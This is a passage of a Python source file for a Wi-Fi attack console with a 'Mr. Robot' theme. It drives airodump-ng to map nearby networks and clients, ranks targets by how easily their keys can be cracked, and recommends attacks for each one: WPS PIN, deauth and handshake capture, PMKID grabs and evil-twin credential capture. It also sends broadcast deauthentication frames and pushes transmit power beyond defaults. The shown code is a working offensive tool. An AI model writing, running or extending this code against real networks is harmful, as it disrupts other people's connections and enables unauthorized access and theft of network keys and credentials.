    previous snapshot, and stash it on the dict as s['pps']. `prev` maps MAC →
    (packets, monotonic_time) from the last frame and is updated in place. First
    sighting has no baseline, so pps stays None (shown as '?') until the next
    frame — honest: we don't guess a rate we haven't measured yet."""
    if prev is None:
        prev = {}
    for s in stations or []:
        if not isinstance(s, dict):
            continue
        mac = (s.get("mac") or "").upper()
        pk = _sta_packets(s)
        if mac in prev:
            opk, ot = prev[mac]
            dt = now_mono - ot
            if dt > 0:
                s["pps"] = max(0.0, (pk - opk) / dt)
        else:
            s.setdefault("pps", None)
        prev[mac] = (pk, now_mono)
    return stations


def _ap_activity_summary(devices, now=None):
    """A compact 'how active is this network' chip from the LAST scan's recorded
    stations: device count + how many were heard recently (the live ones) + the
    freshest last-heard time. Recency drives it because a network with devices
    transmitting NOW is the one where a handshake is capturable immediately.
    Returns (text, sort_key) — higher sort_key = more active, for ordering."""
    now = now if now is not None else time.time()
    devices = [d for d in (devices or []) if isinstance(d, dict)]
    n = len(devices)
    if not n:
        return (f"{GHOST}no devices{RESET}", (-1, -1.0, 0))
    ages = [a for a in (_sta_age(d, now) for d in devices) if a is not None]
    frames = sum(_sta_packets(d) for d in devices)
    fresh = min(ages) if ages else None
    live = sum(1 for a in ages if a < 60)      # heard in the last minute
    if fresh is None:
        chip, key = f"{GHOST}? seen{RESET}", 0.0
    elif fresh < 5:
        chip, key = f"{NEON_GREEN}●now{RESET}", 1000.0
    elif fresh < 60:
        chip, key = f"{NEON_GREEN}●{int(fresh)}s{RESET}", 500.0 - fresh
    elif fresh < 3600:
        chip, key = f"{NEON_YELLOW}{int(fresh // 60)}m{RESET}", 60.0 - fresh / 60
    else:
        chip, key = f"{GHOST}{int(fresh // 3600)}h{RESET}", -fresh / 3600
    lcol = NEON_GREEN if live else GHOST
    text = f"{lcol}{n}dev{RESET} {chip}"
    # sort by: live devices, then recency key, then total traffic volume
    return (text, (live, key, frames))


def _is_hidden(ap):
    """True when an AP's network name is cloaked (airodump shows no ESSID)."""
    if not isinstance(ap, dict):
        return False
    e = (ap.get("essid") or "").strip()
    return (not e) or e == "<hidden>" or e.lower().startswith("<length")


def group_networks(aps, stations):
    """Fold APs that share one ESSID into a single logical NETWORK — the way a
    phone sees it. One named network is usually several BSSIDs: a 2.4 + 5 (+6)
    band-steered router, a mesh with satellite nodes, or an added range-extender.
    Returns groups (most members first); each: essid, members[aps], bands(set),
    clients(int), vendors(set), kind. Hidden/blank names are NOT grouped (no
    shared name) and returned individually. Pure analysis — zero air cost."""
    cli = {}
    for s in stations or []:
        if isinstance(s, dict):
            b = (s.get("bssid") or "").upper()
            cli[b] = cli.get(b, 0) + 1

    def mk(essid, members):
        bands = {band_of(m) for m in members}
        vendors = {oui_vendor(m.get("bssid", "")) or "" for m in members}
        vendors.discard("")
        n_cli = sum(cli.get((m.get("bssid") or "").upper(), 0) for m in members)
        if len(members) == 1:
            kind = "single"
        elif len(bands - {"?"}) > 1:
            kind = "band-steer"          # same name across 2.4/5/6 GHz
        else:
            kind = "mesh/extender"       # several BSSIDs on the same band
        return {"essid": essid, "members": members, "bands": bands,
                "clients": n_cli, "vendors": vendors, "kind": kind}

    groups, singles = {}, []
    for a in aps or []:
        if not isinstance(a, dict):
            continue
        if _is_hidden(a):
            singles.append(a)
            continue
        groups.setdefault((a.get("essid") or "").strip(), []).append(a)
    out = [mk(e, m) for e, m in groups.items()]
    out += [mk(a.get("essid") or "<hidden>", [a]) for a in singles]
    out.sort(key=lambda g: (len(g["members"]), g["clients"]), reverse=True)
    return out


def _scan_snapshot(aps, stations):
    """A snapshot of what one scan saw: sets of AP BSSIDs and client MACs."""
    ab = {(a.get("bssid") or "").upper() for a in (aps or []) if isinstance(a, dict)}
    cm = {(s.get("mac") or "").upper() for s in (stations or []) if isinstance(s, dict)}
    ab.discard("")
    cm.discard("")
    return {"aps": ab, "clients": cm}


def _scan_delta(prev, aps, stations):
    """What changed since the `prev` snapshot (from _scan_snapshot): APs/clients
    that newly appeared and ones now gone. prev falsy → first scan, reported as a
    baseline (not as churn). Pure set math on real observations."""
    now = _scan_snapshot(aps, stations)
    if not prev:
        return {"first": True, "new_aps": set(), "gone_aps": set(),
                "new_clients": set(), "gone_clients": set(), "now": now}
    return {"first": False,
            "new_aps": now["aps"] - prev.get("aps", set()),
            "gone_aps": prev.get("aps", set()) - now["aps"],
            "new_clients": now["clients"] - prev.get("clients", set()),
            "gone_clients": prev.get("clients", set()) - now["clients"],
            "now": now}


def classify_security(ap):
    """Classify an AP's REAL security from airodump's Privacy/Cipher/Auth fields —
    the distinction a pro lives by. Returns a dict:
      kind · label · tag (compact) · psk_crackable · pmf · verdict (honest).
    No-fake rule: this is what actually decides whether an offline PSK crack is
    even possible, so attacks are gated/annotated on it, never on the crude
    'is WPA in the string' test.

    The result depends only on the three security fields, so it is computed by a
    cached helper — the scan view calls this many times per AP per frame (sort
    key, crackable count, PMF tag, security cell), and this collapses that to one
    real computation per distinct (privacy, auth, cipher)."""
    return _classify_security(ap.get("privacy") or "", ap.get("auth") or "",
                              ap.get("cipher") or "")


@functools.lru_cache(maxsize=512)
def _classify_security(privacy, auth_f, cipher):
    priv = privacy.upper()
    auth = auth_f.upper()
    ciph = cipher.upper()
    has_wpa3 = "WPA3" in priv or "SAE" in auth
    has_wpa2 = "WPA2" in priv
    has_wpa = "WPA" in priv

    def d(kind, label, tag, crackable, pmf, verdict):
        return {"kind": kind, "label": label, "tag": tag,
                "psk_crackable": crackable, "pmf": pmf, "verdict": verdict}

    if "MGT" in auth:
        return d("enterprise", "Enterprise 802.1X", "ENT", False, has_wpa3,
                 "802.1X/RADIUS — NO pre-shared key to crack. This is evil-twin + "
                 "EAP-credential capture territory, not handshake cracking.")
    if "WEP" in priv:
        return d("wep", "WEP", "WEP", True, False,
                 "WEP is broken — crack it by capturing IVs (aircrack-ng PTW/KoreK), "
                 "NOT with the WPA handshake/PMKID tools here.")
    if "OWE" in auth or "OWE" in priv:
        return d("owe", "OWE (Enhanced Open)", "OWE", False, True,
                 "Open but encrypted — there is NO password to recover. Only "
                 "rogue-AP / MITM applies. PMF on (deauth blocked).")
    if priv in ("", "OPN") or "OPN" in priv:
        return d("open", "Open", "OPEN", False, False,
                 "No password at all — just connect. Rogue-AP / captive-portal "
                 "work, nothing to crack.")
    if has_wpa3 and has_wpa2:
        return d("transition", "WPA2/3-PSK", "W2/3", True, False,
                 "Transition mode — the WPA2 PSK 4-way handshake IS crackable "
                 "offline. PMF is optional here, so deauth may still drop clients.")
    if has_wpa3:
        return d("wpa3_sae", "WPA3-SAE", "WPA3", False, True,
                 "Pure WPA3/SAE — no offline 4-way PSK to crack and PMF blocks "
                 "deauth. Needs online SAE guessing / Dragonblood, or a downgrade.")
    if has_wpa2:
        tk = "/TKIP" if "TKIP" in ciph and "CCMP" not in ciph else ""
        return d("wpa_psk", "WPA2-PSK" + tk, "WPA2", True, False,
                 "WPA2-PSK — capture the 4-way handshake or PMKID, then crack "
                 "offline. The bread-and-butter target.")
    if has_wpa:
        return d("wpa_psk", "WPA-PSK", "WPA", True, False,
                 "Legacy WPA-PSK (TKIP) — handshake/PMKID is crackable offline.")
    return d("unknown", priv or "?", "?", has_wpa, False,
             "Unrecognized security — verify with a scan before attacking.")


def _sec_color(kind):
    """Palette colour for a security kind (go=green, hard=cyan, ent=purple…)."""
    return {
        "wpa_psk": NEON_GREEN, "transition": NEON_GREEN, "wep": NEON_YELLOW,
        "wpa3_sae": NEON_CYAN, "owe": NEON_CYAN, "enterprise": NEON_PURPLE,
        "open": RED, "unknown": GHOST,
    }.get(kind, GHOST)


def _sec_tag(ap, pad=0):
    """A compact coloured security tag for target rows (WPA2 / WPA3 / ENT …)."""
    s = classify_security(ap)
    tag = s["tag"]
    if pad:
        tag = f"{tag:<{pad}}"
    return f"{_sec_color(s['kind'])}{tag}{RESET}"


def _sec_cell(ap, width=5):
    """Fixed-width coloured security tag + an honest crackable marker, for the
    'see everything' scan table. The ✓/· says whether an OFFLINE PSK crack is even
    possible (classify_security), so the table never implies WPA3-SAE / Enterprise
    / Open are crackable when they aren't. Plain-width is applied BEFORE colour so
    columns stay aligned regardless of ANSI length."""
    s = classify_security(ap)
    tag = f"{s['tag']:<{width}}"[:width]
    mark = f"{NEON_GREEN}✓{RESET}" if s["psk_crackable"] else f"{GHOST}·{RESET}"
    return f"{_sec_color(s['kind'])}{tag}{RESET} {mark}"


def band_breakdown(aps):
    """Honest per-band AP counts for a scan, e.g. {'2.4': 28, '5': 17, '6': 2}.
    Uses band_of (verified 6 GHz tag + real channel number), never a guess."""
    out = {}
    for a in aps:
        out[band_of(a)] = out.get(band_of(a), 0) + 1
    return out


def _band_summary(aps):
    """Compact coloured '2.4:28  5:17  6:2' band-spread string for scan headers."""
    bd = band_breakdown(aps)
    order = [("2.4", NEON_GREEN), ("5", NEON_CYAN), ("6", NEON_YELLOW),
             ("?", GHOST)]
    parts = [f"{col}{b}:{bd[b]}{RESET}" for b, col in order if bd.get(b)]
    return "  ".join(parts)


def _clear_screen():
    if _TTY:
        print("\033[H\033[J", end="")


_GLITCH_CHARS = "▓▒░#@%&/\\|<>_=+*"


def _glitch(text, amount=0.12):
    """Randomly corrupt a fraction of characters (same length → keeps layout).

    Only meant for decorative text under the Mr. Robot theme; spaces are left
    alone so column alignment survives.
    """
    if not _TTY:
        return text
    out = []
    for ch in text:
        if ch != " " and random.random() < amount:
            out.append(random.choice(_GLITCH_CHARS))
        else:
            out.append(ch)
    return "".join(out)


def _glitch_bar(width=56):
    """A thin animated 'signal corruption' strip for the Mr. Robot theme."""
    cells = []
    for _ in range(width):
        r = random.random()
        if r < 0.08:
            cells.append(f"{NEON_PINK}{random.choice('▚▞▛▜')}{RESET}")
        elif r < 0.20:
            cells.append(f"{NEON_CYAN}{random.choice('▁▂▃')}{RESET}")
        else:
            cells.append(f"{GRID}·{RESET}")
    return "".join(cells)


def is_mrrobot():
    return CURRENT_THEME == "mrrobot"


def _ap_power(a):
    try:
        return int(a["power"])
    except (ValueError, KeyError):
        return -999


def _target_score(ap, state=None):
    """Crack-likelihood score for ordering attacks EASY-WINS-FIRST (higher = more
    likely / faster to yield a key). Combines the real signals: WPS unlocked (fast
    Pixie/PIN win), live associated clients (a handshake is then trivial), signal
    strength (reliable capture), and a vendor with known default-key schemes
    (instant guesses). Pure ordering — it never changes WHAT is attacked
    (classify_security still decides crackability), only the order."""
    score = 0.0
    if ap.get("wps_ver") and not ap.get("wps_locked"):
        score += 1000
    if state:
        b = (ap.get("bssid") or "").upper()
        n = sum(1 for s in state.get("stations", [])
                if (s.get("bssid") or "").upper() == b)
        score += 200 * min(n, 5)
    score += _ap_power(ap) + 100               # -100..0 dBm → ~0..100
    vendor = (oui_vendor(ap.get("bssid", "")) or "").lower()
    if any(k in vendor for k in ("netgear", "arris", "technicolor", "sagemcom",
                                 "huawei", "zyxel", "tp-link", "sky", "vodafone",
                                 "spectrum", "altice")):
        score += 50
    if classify_security(ap).get("kind") == "wpa_psk":
        score += 20                            # plain PSK slightly over transition
    return score


def recommend_attack(ap, state=None):
    """Pick the single fastest VIABLE attack for one AP from its real profile, with
    a one-line why and a rough confidence (0-100) from the actual signals: security
    kind (classify_security decides what's even possible), live associated clients,
    signal strength, and WPS state. Advice/ordering ONLY — it never fabricates a
    result; the named attack still runs its own real capture/crack elsewhere."""
    ap = ap or {}
    s = classify_security(ap)
    kind = s["kind"]
    clients = 0
    if state:
        b = (ap.get("bssid") or "").upper()
        clients = sum(1 for st in state.get("stations", [])
                      if (st.get("bssid") or "").upper() == b)
    pwr = _ap_power(ap)
    sig = max(0, pwr + 100) if pwr > -999 else 0        # -100..0 dBm -> ~0..100
    wps_open = bool(ap.get("wps_ver") and not ap.get("wps_locked"))

    def r(attack, why, conf, transmits=True, needs_clients=False):
        return {"attack": attack, "why": why,
                "confidence": int(max(0, min(100, conf))),
                "transmits": transmits, "needs_clients": needs_clients,
                "kind": kind, "clients": clients}

    if wps_open:
        return r("WPS Pixie-Dust / PIN", "WPS unlocked — offline PIN recovery is "
                 "the fastest key, no handshake needed.", 70 + sig * 0.3)
    if kind == "open":
        return r("Rogue-AP / captive portal", "Open network — no key to crack; "
                 "evil-twin / portal only.", 95, transmits=False)
    if kind == "wep":
        return r("WEP IV crack", "WEP is broken — collect IVs and crack with "
                 "aircrack-ng (PTW), not the WPA tools.", 60 + sig * 0.3)
    if kind == "enterprise":
        return r("Evil-twin + EAP capture", "802.1X — no PSK; stand up "
                 "hostapd-wpe to capture RADIUS/EAP creds.", 40 + sig * 0.2)
    if kind == "owe":
        return r("Rogue-AP / MITM", "OWE — encrypted but no password; only "
                 "rogue-AP / downgrade applies.", 30, transmits=False)
    if kind == "wpa3_sae":
        return r("Evil-twin / downgrade", "Pure WPA3-SAE — no offline PSK, PMF "
                 "blocks deauth; downgrade lure or online SAE only.", 25 + sig * 0.1)
    if kind in ("wpa_psk", "transition"):
        if clients > 0:
            return r("Deauth + handshake capture", f"{clients} client(s) up — a "
                     "forced reconnect yields the 4-way handshake fast, then crack "
                     "offline.", 55 + sig * 0.4 + min(clients, 4) * 5,
                     needs_clients=True)
        return r("PMKID clientless grab", "PSK but no clients to deauth — solicit "
                 "the PMKID from the AP directly, then crack offline.", 45 + sig * 0.4)
    return r("Scan / verify", "Unrecognized security — rescan before attacking.",
             10, transmits=False)


def render_scan(aps, stations, remaining, total):
    """Draw a live AP table with each AP's clients nested beneath it.

    Flicker-free, SCROLL-free redraw: the whole frame is built as a list of lines,
    capped to the real terminal height, and written in ONE shot from cursor-home
    with a per-line clear. This is the fix for the old stacking/cascade bug — the
    previous version printed a frame taller than the screen every second, so the
    terminal scrolled instead of redrawing in place. Channels are shown with their
    real band (fmt_channel) so 5 GHz and 6 GHz are never confused."""
    # Live activity: annotate every station with a real packets-per-second rate
    # (delta since the last frame), kept in a cache across the 1 Hz redraws, so
    # each device's nested row shows HOW ACTIVE it is right now — not just a
    # cumulative count. A counter reset between scans clamps to 0 (never fake /
    # negative). During a band scan the radio hops channels, so this is an honest
    # lower bound; park on one AP (Inspect → w) for the exact parked rate.
    if not hasattr(render_scan, "_prev"):
        render_scan._prev = {}
    _annotate_live_rates(stations, render_scan._prev, time.monotonic())

    # Group stations under their AP.
    by_ap = {}
    for s in stations:
        by_ap.setdefault(s["bssid"].upper(), []).append(s)

    # SEE EVERYTHING: show ALL networks, not just WPA — open, WEP, WPA2/3,
    # Enterprise, OWE all appear with an honest security tag + crackable marker.
    # Crackable PSK targets float to the top (then clients, then signal) so the
    # best targets lead, but nothing is hidden.
    allaps = list(aps)
    for a in allaps:
        a["clients"] = len(by_ap.get(a["bssid"].upper(), []))
    allaps.sort(key=lambda a: (classify_security(a)["psk_crackable"],
                               a["clients"] > 0, _ap_power(a)), reverse=True)

    crackable = sum(1 for a in allaps if classify_security(a)["psk_crackable"])
    total_clients = sum(a["clients"] for a in allaps)
    bar = "█" * int(20 * (total - remaining) / total) if total else ""
    cols, rows = shutil.get_terminal_size((100, 40))

    lines = []
    if is_mrrobot():
        lines.append("  " + _glitch_bar(56))
        title = _glitch("live scan", 0.18)
        lines.append(f"{BOLD}{NEON_PINK}  {title} {RESET}{DIM}{bar:<20}{RESET} "
                     f"{remaining:2d}s left   {NEON_CYAN}Ctrl-C to stop early"
                     f"{RESET}")
    else:
        lines.append(f"{BOLD}{BLUE}  live scan {RESET} {DIM}{bar:<20}{RESET} "
                     f"{remaining:2d}s left   {CYAN}Ctrl-C to stop early{RESET}")
    lines.append(f"  {BOLD}{len(allaps)}{RESET} networks "
                 f"({NEON_GREEN}{crackable} crackable{RESET}) · "
                 f"{total_clients} clients   {_band_summary(allaps)}")
    lines.append("")
    lines.append(f"  {BOLD}{'PWR':>4}  {'CL':>3}  {'BAND':<4} {'CH':>3}  "
                 f"{'SEC':<5} CR  {'BSSID':<17}  ESSID{RESET}")

    # Budget rows to the real terminal height so the frame never scrolls.
    budget = max(5, rows - len(lines) - 1)
    shown = 0          # total AP + client lines placed
    ap_rows = 0        # APs actually shown (for an honest "N more" note)
    for a in allaps:
        if shown >= budget - 1:          # keep one line for the "+N more" note
            break
        c = f"{GREEN}{a['clients']:>3}{RESET}" if a["clients"] else \
            f"{DIM}{a['clients']:>3}{RESET}"
        # [PMF] = 802.11w deauth-resistant (WPA3/OWE) — a glance says which targets
        # will IGNORE a deauth, so you don't waste a cycle on them. Honest: this is
        # derived from the security type; the live beacon MFP sniff (detect_pmf)
        # still runs before any real deauth.
        ptag = (f" {YELLOW}[PMF]{RESET}" if classify_security(a).get("pmf")
                else "")
        lines.append(f"  {a['power']:>4}  {c}  {_band_cell(a)} "
                     f"{_chan_num(a):>3}  {_sec_cell(a)}  {a['bssid']:<17}  "
                     f"{a['essid']}{_wps_tag(a)}{ptag}")
        shown += 1
        ap_rows += 1
        # Nested live client list for this AP, as space allows. Each device row
        # shows a LIVE activity meter (real packets-per-second) + how long ago it
        # was last heard, so you see how busy every device is straight from the
        # scan table — no need to open Inspect.
        _now = time.time()
        for s in by_ap.get(a["bssid"].upper(), []):
            if shown >= budget - 1:
                break
            lines.append(f"        {CYAN}└─{RESET} {s['power']:>4}dBm "
                         f"{s['mac']}  {_activity_meter(s.get('pps'), width=6)}  "
                         f"{_age_tag(_sta_age(s, _now))}")
            shown += 1
    if len(allaps) > ap_rows:
        lines.append(f"  {DIM}… {len(allaps) - ap_rows} more network(s) off-screen "
                     f"(resize the terminal to see all){RESET}")

    # One write: home, each line cleared to EOL, then clear to end of screen so a
    # shorter frame leaves nothing behind. No per-line scrolling.
    if _TTY:
        frame = "\033[H" + "".join(ln + "\033[K\n" for ln in lines) + "\033[J"
        sys.stdout.write(frame)
        sys.stdout.flush()
    else:
        print("\n".join(lines))


def _newest_csv(prefix):
    """The newest airodump CSV for this prefix, whatever number airodump chose.
    airodump-ng appends an incrementing -NN; hardcoding -01 breaks if a higher
    number gets used, so we always read the freshest real file (or None)."""
    files = glob.glob(prefix + "-*.csv")
    return max(files, key=os.path.getmtime) if files else None


def scan(iface, seconds, workdir, band="bg"):
    """Live-scan all channels with an updating on-screen table."""
    prefix = os.path.join(workdir, "scan")
    # Clear ALL old scan CSVs so airodump reuses -01 and we never read a stale one.
    for old in glob.glob(prefix + "-*.csv"):
        try:
            os.remove(old)
        except OSError:
            pass

    proc = subprocess.Popen(
        ["airodump-ng"] + _airodump_band_args(iface, band) +
        ["--write", prefix, "--output-format", "csv",
         "--write-interval", "1", iface],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
    )
    # Resolve the 6 GHz-radio verdict ONCE (an `iw phy info` parse) instead of on
    # every 1 Hz frame — only meaningful for a '6' scan; cheap no-op otherwise.
    has6 = (bool(supported_frequencies(iface_phy(iface), want=("6",),
                                       tx_only=False)) if band == "6" else None)
    aps, stations = [], []
    try:
        for remaining in range(seconds, 0, -1):
            csv = _newest_csv(prefix)
            if csv:
                aps, stations = parse_airodump_csv(csv)
                aps = _tag_band(aps, band, iface, has6=has6)
            render_scan(aps, stations, remaining, seconds)
            time.sleep(1)
    except KeyboardInterrupt:
        pass
    finally:
        _stop(proc)
        print()

    csv = _newest_csv(prefix)
    if not csv:
        return [], []
    a, s = parse_airodump_csv(csv)
    return _tag_band(a, band, iface, has6=has6), s


def apply_rf_boost(iface, state):
    """Push the radio for maximum reach: unlock channels + raise TX power.

    Seeing a distant AP/client is ultimately RX-limited by the adapter, but two
    software knobs genuinely widen what you can observe and reach:
      • regulatory domain — unlocks extra 2.4/5 GHz channels some regions hide,
        so APs parked on ch 12-14 or DFS channels become visible;
      • TX power — a stronger deauth reaches farther, so active discovery drags
        in idle/distant clients a passive listen never sees.
    OPSEC note surfaced when enabled: louder TX = more reach but a bigger,
    more detectable on-air signature.
    """
    did = []
    dom = (state.get("reg_domain") or "").strip().upper()
    if dom and shutil.which("iw"):
        _mark_rf_touched()
        run(["iw", "reg", "set", dom])
        did.append(f"reg domain → {dom}")
    if shutil.which("iw"):
        # Ask for a high fixed power; the driver clamps to its own legal ceiling
        # or refuses outright. We do NOT claim "max" — we read the power back and
        # report only the REAL achieved dBm, so the number shown is the card's
        # actual level, never a wish. If it can't be read, we say so plainly.
        _mark_rf_touched()
        req = run(["iw", "dev", iface, "set", "txpower", "fixed", "3000"])
        if req.returncode != 0:
            run(["iw", "dev", iface, "set", "txpower", "auto"])
        txt = capture(["iw", "dev", iface, "info"])
        m = re.search(r"txpower\s+([\d.]+)\s*dBm", txt)
        if m:
            did.append(f"TX power now {m.group(1)} dBm (real, card-reported)")
        elif req.returncode != 0:
            did.append("TX power: driver refused the change")
        else:
            did.append("TX power change requested (card reported no level)")
        # Power-save OFF: keep the radio awake to hear faint, distant replies.
        # Pure RX-range win, transmits nothing. Only reported if it really took.
        if _disable_power_save(iface):
            did.append("power-save off (radio stays awake for weak replies)")
        # Extreme profile only: lock slow legacy rates so injected frames reach
        # farther. Reported only when the driver actually accepts the lock.
        if state.get("low_rate") and _lock_low_rate(iface):
            did.append("TX rate locked to legacy 1-11 Mbps (longer-haul frames)")
    return did


def _parse_netxml_aps(path):
    """Pull APs out of a kismet .netxml capture-log (the sidecar airodump writes
    next to a .cap). Returns AP dicts with the SAME shape as parse_airodump_csv so
    they merge cleanly. Tolerant regex parse (no XML entity expansion, safe on a
    truncated/huge log); a field that isn't present is simply omitted, never
    guessed. Encryption tokens map to the airodump privacy/auth strings the rest
    of the panel already understands."""
    out = []
    try:
        with open(path, encoding="utf-8", errors="replace") as fh:
            text = fh.read()
    except OSError:
        return out
    for block in re.findall(r"<wireless-network\b.*?</wireless-network>",
                            text, re.S):
        bm = re.search(r"<BSSID>\s*([0-9A-Fa-f:]{17})\s*</BSSID>", block)
        if not bm:
            continue
        bssid = bm.group(1).upper()
        em = re.search(r"<essid[^>]*>(.*?)</essid>", block, re.S)
        essid = _htmlmod.unescape(em.group(1).strip()) if em else ""
        cm = re.search(r"<channel>\s*(\d+)\s*</channel>", block)
        channel = cm.group(1) if cm else ""
        enc = " ".join(e.upper() for e in
                       re.findall(r"<encryption>\s*(.*?)\s*</encryption>",
                                  block, re.S))
        if "WPA2" in enc or "RSN" in enc:
            privacy = "WPA2"
        elif "WPA" in enc:
            privacy = "WPA"
        elif "WEP" in enc:
            privacy = "WEP"
        elif enc and "NONE" in enc:
            privacy = "OPN"
        else:
            privacy = ""
        if "WPA" in enc or "RSN" in enc:
            if any(t in enc for t in ("EAP", "MGT", "802.1X", "1X")):
                auth = "MGT"
            elif "SAE" in enc:
                auth = "SAE"
            else:
                auth = "PSK"      # netxml usually omits the PSK token on home nets
        else:
            auth = ""
        out.append({"bssid": bssid, "channel": channel, "privacy": privacy,
                    "cipher": "", "auth": auth, "power": "", "essid": essid})
    return out


def absorb_disk_aps(state, announce=True):
    """Fold every AP/BSSID already recorded on disk (past airodump CSVs and kismet
    netxml logs in the workdir) into the live map, so EVERY scan and attack starts
    from the full history instead of a blank slate — more targets for crack-all,
    autopwn and the scan table at ZERO air cost (it reads files, transmits
    nothing). Honest: these are REAL past observations, so imported entries carry
    NO signal (power blanked) until a live scan refreshes them, nothing is
    invented, and a BSSID already live (with real signal) is never overwritten by
    its stale copy. Returns the count of NEW BSSIDs added."""
    workdir = state.get("workdir") or "."
    valid = re.compile(r"^[0-9A-Fa-f]{2}(:[0-9A-Fa-f]{2}){5}$")
    try:
        csvs = sorted(glob.glob(os.path.join(workdir, "*.csv")),
                      key=os.path.getmtime, reverse=True)[:600]
        nets = sorted(glob.glob(os.path.join(workdir, "*.netxml")),
                      key=os.path.getmtime, reverse=True)[:600]
    except OSError:
        return 0
    found = {}
    for c in csvs:
        aps, _ = parse_airodump_csv(c)
        for a in aps:
            b = (a.get("bssid") or "").upper()
            if valid.match(b) and b != "FF:FF:FF:FF:FF:FF":
                found[b] = {**found.get(b, {}), **a}
    for n in nets:
        for a in _parse_netxml_aps(n):
            b = a["bssid"].upper()
            if valid.match(b):
                found[b] = {**a, **found.get(b, {})}   # CSV data wins over netxml
    if not found:
        return 0
    # Stale: blank signal + tag source so nothing masquerades as a live sighting.
    for a in found.values():
        a["power"] = ""
        a.setdefault("source", "disk")
    before = {(x.get("bssid") or "").upper() for x in state.get("aps", [])}
    n_new = sum(1 for b in found if b not in before)
    state["aps"] = _merge_aps(state.get("aps", []), list(found.values()))
    if announce and n_new:
        ok(f"recall: imported {BOLD}{n_new}{RESET} past BSSID(s) from "
           f"{len(csvs) + len(nets)} on-disk record(s) into the map "
           f"{GHOST}(stale — re-scan to refresh signal){RESET}")
    return n_new


def _merge_aps(old, new):
    """Union AP lists by BSSID, keeping the strongest signal seen."""
    by = {a["bssid"].upper(): a for a in old}
    for a in new:
        k = a["bssid"].upper()
        if k not in by or _ap_power(a) > _ap_power(by[k]):
            by[k] = {**by.get(k, {}), **a}
    return list(by.values())


def _merge_stations(old, new):
    """Union client lists by MAC. Keeps the strongest signal seen, but ALSO rolls
    the activity fields forward across sightings: the latest last_seen and the
    highest packet count win regardless of which record had the stronger signal,
    so 'how active' reflects the most recent real observation, not a stale one."""
    def pw(s):
        try:
            return int(s.get("power", -999))
        except (ValueError, TypeError):
            return -999
    by = {s["mac"].upper(): s for s in old}
    for s in new:
        k = s["mac"].upper()
        if k not in by:
            by[k] = s
            continue
        cur = by[k]
        # Base record = whichever had the stronger signal (keeps best power/bars).
        base = s if pw(s) > pw(cur) else cur
        other = cur if base is s else s
        merged = {**other, **base}
        # Latest activity wins no matter which record it came from.
        if _adump_epoch(s.get("last_seen")) >= _adump_epoch(cur.get("last_seen")):
            merged["last_seen"] = s.get("last_seen") or merged.get("last_seen")
            if s.get("probes"):
                merged["probes"] = s["probes"]
        merged["packets"] = str(max(_sta_packets(s), _sta_packets(cur)))
        # Earliest first_seen is the true first sighting.
        fa, fb = _adump_epoch(s.get("first_seen")), _adump_epoch(cur.get("first_seen"))
        if fa and fb:
            merged["first_seen"] = s["first_seen"] if fa <= fb else cur["first_seen"]
        by[k] = merged
    return list(by.values())


def deep_client_sweep(iface, aps, workdir, per_channel=5, active=False):
    """Lock onto each AP channel in turn and accumulate ALL clients.

    Channel-hopping misses clients; parking on each channel for a few seconds
    reliably surfaces every associated station across all APs. With `active`,
    a broadcast deauth is sent each second to provoke idle/hidden clients into
    reassociating so they become visible.
    """
    channels = sorted({a["channel"] for a in aps if a["channel"].isdigit()},
                      key=int)
    if not channels:
        return aps, []

    prefix = os.path.join(workdir, "sweep")
    ap_map = {a["bssid"].upper(): a for a in aps}
    all_stations = {}                       # mac -> latest station record
    total = len(channels) * per_channel
    elapsed = 0

    try:
        for ch in channels:
            for old in glob.glob(prefix + "-*.csv"):   # clear so -01 is reused
                try:
                    os.remove(old)
                except OSError:
                    pass
            proc = subprocess.Popen(
                ["airodump-ng", "-c", ch, "--write", prefix,
                 "--output-format", "csv", "--write-interval", "1", iface],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            )
            aps_here = [a for a in ap_map.values() if a["channel"] == ch]
            try:
                for _ in range(per_channel):
                    _c = _newest_csv(prefix)
                    a2, st = parse_airodump_csv(_c) if _c else ([], [])
                    for a in a2:                       # merge any new APs
                        ap_map.setdefault(a["bssid"].upper(), a)
                        if a["channel"] == ch and \
                                a["bssid"].upper() not in \
                                {x["bssid"].upper() for x in aps_here}:
                            aps_here.append(a)
                    for s in st:
                        all_stations[s["mac"].upper()] = s
                    # Active discovery: nudge idle clients into the open.
                    if active:
                        for a in aps_here:
                            run(deauth_cmd(1, a["bssid"],
                                           "FF:FF:FF:FF:FF:FF", iface))
                    render_scan(list(ap_map.values()),
                                list(all_stations.values()),
                                total - elapsed, total)
                    mode = f"{RED}active{RESET}" if active else "passive"
                    print(f"\n  {DIM}sweeping channel {ch} ({mode}) — "
                          f"dedicated listen for the full client list{RESET}")
                    time.sleep(1)
                    elapsed += 1
            finally:
                _stop(proc)
    except KeyboardInterrupt:
        pass
    finally:
        print()

    return list(ap_map.values()), list(all_stations.values())


def choose_ap(aps, stations, mem=None):
    # Only WPA/WPA2 networks are meaningful handshake targets.
    aps = [a for a in aps if "WPA" in a["privacy"]]
    if not aps:
        die("no WPA/WPA2 access points found in range")

    # Count associated clients per AP + build an activity summary, so the picker
    # shows HOW ACTIVE each target's devices are (not just how many). Recency is
    # the real signal: a network with a device transmitting NOW is the one you
    # can grab a handshake from immediately.
    now = time.time()
    devs_by = {}
    for s in stations:
        devs_by.setdefault(s["bssid"].upper(), []).append(s)
    for a in aps:
        d = devs_by.get(a["bssid"].upper(), [])
        a["clients"] = len(d)
        a["_act_txt"], a["_act_key"] = _ap_activity_summary(d, now)

    def pw(a):
        try:
            return int(a["power"])
        except ValueError:
            return -999

    # Sort: most-active targets first (live devices + recency), then signal.
    aps.sort(key=lambda a: (a["_act_key"], pw(a)), reverse=True)

    print()
    info("access points (most ACTIVE targets first — a device transmitting now "
         "means a handshake is capturable immediately):")
    print(f"    {BOLD}{'#':>2}  {'CLIENTS':>7}  {'ACTIVITY':<12}  {'PWR':>4}  "
          f"{'BAND':<4} {'CH':>3}  {'✓':<1} {'SECURITY':<17}  {'BSSID':<17}  "
          f"ESSID{RESET}")
    for i, a in enumerate(aps, 1):
        mark = f"{GREEN}{a['clients']:>7}{RESET}" if a["clients"] else \
               f"{DIM}{a['clients']:>7}{RESET}"
        act = _lpad(a.get("_act_txt", ""), 12)
        s = classify_security(a)
        crack = f"{GREEN}✓{RESET}" if s["psk_crackable"] else f"{RED}✗{RESET}"
        sec = f"{_sec_color(s['kind'])}{s['label']:<17}{RESET}"
        flag = target_flags(mem, a)
        fstr = ""
        if flag == "cracked":
            fstr = f"  {GREEN}{BOLD}★cracked{RESET}"
        elif flag == "captured":
